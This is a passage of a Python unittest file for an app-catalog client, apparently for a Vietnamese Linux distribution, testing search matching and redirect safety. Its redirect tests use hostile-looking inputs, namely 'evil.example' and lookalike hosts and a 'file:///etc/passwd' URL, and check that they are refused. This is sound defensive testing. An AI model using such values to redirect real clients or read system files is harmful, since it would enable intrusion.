        self.assertEqual(([], []), apps_api.merge_with_catalog(site, CATALOG, "zzzz"))

    def test_a_site_app_is_the_catalog_app_the_site_names_for_it(self):
        # The site's "Zalo for Linux" is the catalog's zalo-full (app_center_id): searches list it once.
        site = self.site_app("zalo-for-linux", "", "zalo-full")
        self.assertEqual("zalo-full", site[0].app_center_id)
        self.assertEqual("zalo-full", CATALOG.app_for_site("", "zalo-for-linux", "zalo-full").id)
        self.assertEqual(([], []), apps_api.merge_with_catalog(site, CATALOG, "zzzz"))
        # An id the catalog does not have, or one that is not an id at all, leaves the app a site app.
        for unknown in ("no-such-app", "../zalo-full", "Zalo Full"):
            site = self.site_app("zalo-for-linux", "", unknown)
            self.assertEqual(site, apps_api.merge_with_catalog(site, CATALOG, "zzzz")[1], unknown)
        # A Flathub id still wins: the site cannot rename a Flathub app into a recipe.
        self.assertEqual("klickety", CATALOG.app_for_site("org.kde.klickety", "x", "zalo-full").id)

    def test_a_site_app_without_a_flathub_id_or_a_catalog_slug_stays_a_site_app(self):
        site = self.site_app("fotollection", "")
        self.assertIsNone(CATALOG.app_for_site("", "fotollection"))
        self.assertEqual(site, apps_api.merge_with_catalog(site, CATALOG, "zzzz")[1])

    def test_a_flathub_site_app_is_matched_by_its_id_only(self):
        self.assertEqual("klickety", CATALOG.app_for_site("org.kde.klickety", "whatever").id)
        self.assertEqual("google-chrome", CATALOG.app_for_site("com.google.Chrome", "chrome").id)   # an alias
        # A Flathub id the catalog does not have is another app, whatever its slug says.
        self.assertIsNone(CATALOG.app_for_site("org.gnome.Calculator", "chitup-office"))
        site = self.site_app("chitup-office", "org.gnome.Calculator")
        self.assertEqual(site, apps_api.merge_with_catalog(site, CATALOG, "zzzz")[1])

    def test_catalog_matches(self):
        self.assertEqual([a.id for a in apps_api.catalog_matches(CATALOG, "DISCORD")], ["discord"])
        self.assertEqual(apps_api.catalog_matches(CATALOG, ""), [])
        self.assertEqual(apps_api.catalog_matches(CATALOG, "zzzzqqqq"), [])
        accents = {a.id for a in apps_api.catalog_matches(CATALOG, "tro chuyen")}
        self.assertIn("discord", accents)
        # What the app is for, in the words people type (2026-12-11: "quản lý học sinh" found nothing, Veyon was only
        # in the picker). Each word of the query starts a word of the name, summary or keywords, in any order.
        found = lambda query: [a.id for a in apps_api.catalog_matches(CATALOG, query)]
        self.assertEqual(found("quản lý học sinh"), ["veyon-4-11", "veyon-4-7"])
        self.assertEqual(found("hoc sinh quan ly"), ["veyon-4-11", "veyon-4-7"])
        self.assertEqual(found("teamviewer"), ["teamviewer", "rustdesk", "anydesk"])   # TeamViewer by name first
        self.assertEqual("slack", found("slack")[0])   # before the apps whose summary compares them with Slack
        self.assertIn("thunderbird", found("email"))
        self.assertIn("libreoffice", found("soan thao van ban"))
        self.assertEqual(found("oan thao"), [])   # a word's middle is not its start
        self.assertEqual(found("usb boot"), ["ventoy"])
        self.assertEqual(found("rufus"), ["ventoy"])


    def test_a_short_query_matches_word_starts_only(self):
        # Owner check 13/12: "word" listed 1Password. A query of 4 letters or fewer matches the start of a word; a
        # longer one may be inside a name ("torrent" in qBittorrent).
        found = lambda query: [a.id for a in apps_api.catalog_matches(CATALOG, query)]
        self.assertNotIn("mongodb-compass", found("pass"))   # "compass"
        self.assertIn("onlyoffice", found("word"))           # its keyword "word"
        self.assertNotIn("chatbox", found("box"))
        self.assertIn("libreoffice", found("office"))        # 6 letters: inside "LibreOffice"

    def test_obvious_searches_find_the_apps(self):
        # Owner check 13/12: "chat công ty" found Slack and Mattermost, not Zalo nor Teams; some apps had no words
        # for what they are for.
        found = lambda query: {a.id for a in apps_api.catalog_matches(CATALOG, query)}
        self.assertLessEqual({"zalo-full", "teams", "slack", "mattermost", "rocketchat", "element", "webex"},
                             found("chat công ty"))
        self.assertLessEqual({"zalo-full", "teams", "slack"}, found("chat cong ty"))
        for query, app in (("nghe nhạc", "spotify"), ("vpn", "openconnect"), ("anyconnect", "openconnect"),
                           ("ghi chú", "obsidian"), ("chữ ký số", "caramos-ky-so"), ("ky so", "vgca-xeonline"),
                           ("hóa đơn điện tử", "ky-so-da-nang"), ("scratch", "turbowarp"), ("python", "thonny"),
                           ("toán", "geogebra"), ("tô màu", "thecolor"), ("lego", "leocad"), ("tập vẽ", "tuxpaint"),
                           ("bài giảng điện tử", "exelearning"), ("học lập trình", "kturtle"), ("paint", "kolourpaint"),
                           ("tập dùng chuột", "minimouse"), ("xếp hình", "polypad-tangram"), ("trò chơi", "klickety"),
                           ("trò chơi học tập", "gcompris"), ("nhắn tin", "line"), ("gọi thoại", "discord")):
            with self.subTest(query=query):
                self.assertIn(app, found(query))


class RedirectTests(unittest.TestCase):
    def test_redirect_decision(self):
        ok = apps_api.redirect_target_ok
        self.assertTrue(ok("https://apps-api.vietnamlinuxfamily.net/x"))
        self.assertFalse(ok("http://apps-api.vietnamlinuxfamily.net/x"))
        self.assertFalse(ok("ftp://dl.flathub.org/x"))
        self.assertFalse(ok("https://user@dl.flathub.org/x"))
        self.assertFalse(ok("https://dl.flathub.org:8443/x"))
        self.assertFalse(ok("file:///etc/passwd"))
        self.assertTrue(ok("https://dl.flathub.org/x", apps_api.ICON_HOSTS))
        self.assertFalse(ok("https://evil.example/x", apps_api.ICON_HOSTS))
        self.assertFalse(ok("https://dl.flathub.org.evil.example/x", apps_api.ICON_HOSTS))

    def test_handler_refuses_without_network(self):
        request = urllib.request.Request("https://apps-api.vietnamlinuxfamily.net/api/apps")
        handler = apps_api._SafeRedirects(apps_api.ICON_HOSTS)
        for target in ("http://dl.flathub.org/a", "https://evil.example/a", "/relative-stays-on-the-api-host"):
            with self.assertRaises(apps_api.RedirectRefused):
                handler.redirect_request(request, None, 302, "Found", {}, target)
        again = handler.redirect_request(request, None, 302, "Found", {}, "https://dl.flathub.org/a")
        self.assertEqual(again.full_url, "https://dl.flathub.org/a")

    def test_refused_redirect_maps_to_kinds(self):
        class Refusing(FakeOpener):
            def __call__(self, request, timeout=None):
                raise apps_api.RedirectRefused("no")

        api = apps_api.AppsApi(apps_api.ApiCache(Path(tempfile.mkdtemp())), lang="vi", opener=Refusing(), version="1")
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.search("x")
        self.assertEqual(ctx.exception.kind, "bad-answer")
        self.assertIsNone(api.icon_file("https://dl.flathub.org/a.png"))


class ResponseGateTests(unittest.TestCase):
    def test_older_response_is_ignored(self):
        gate = apps_api.ResponseGate()
        first = gate.next_token()
        second = gate.next_token()
        self.assertGreater(second, first)
        self.assertFalse(gate.accept(first))
        self.assertTrue(gate.accept(second))
        third = gate.next_token()
        self.assertFalse(gate.accept(second))
        self.assertTrue(gate.accept(third))


if __name__ == "__main__":
    unittest.main()
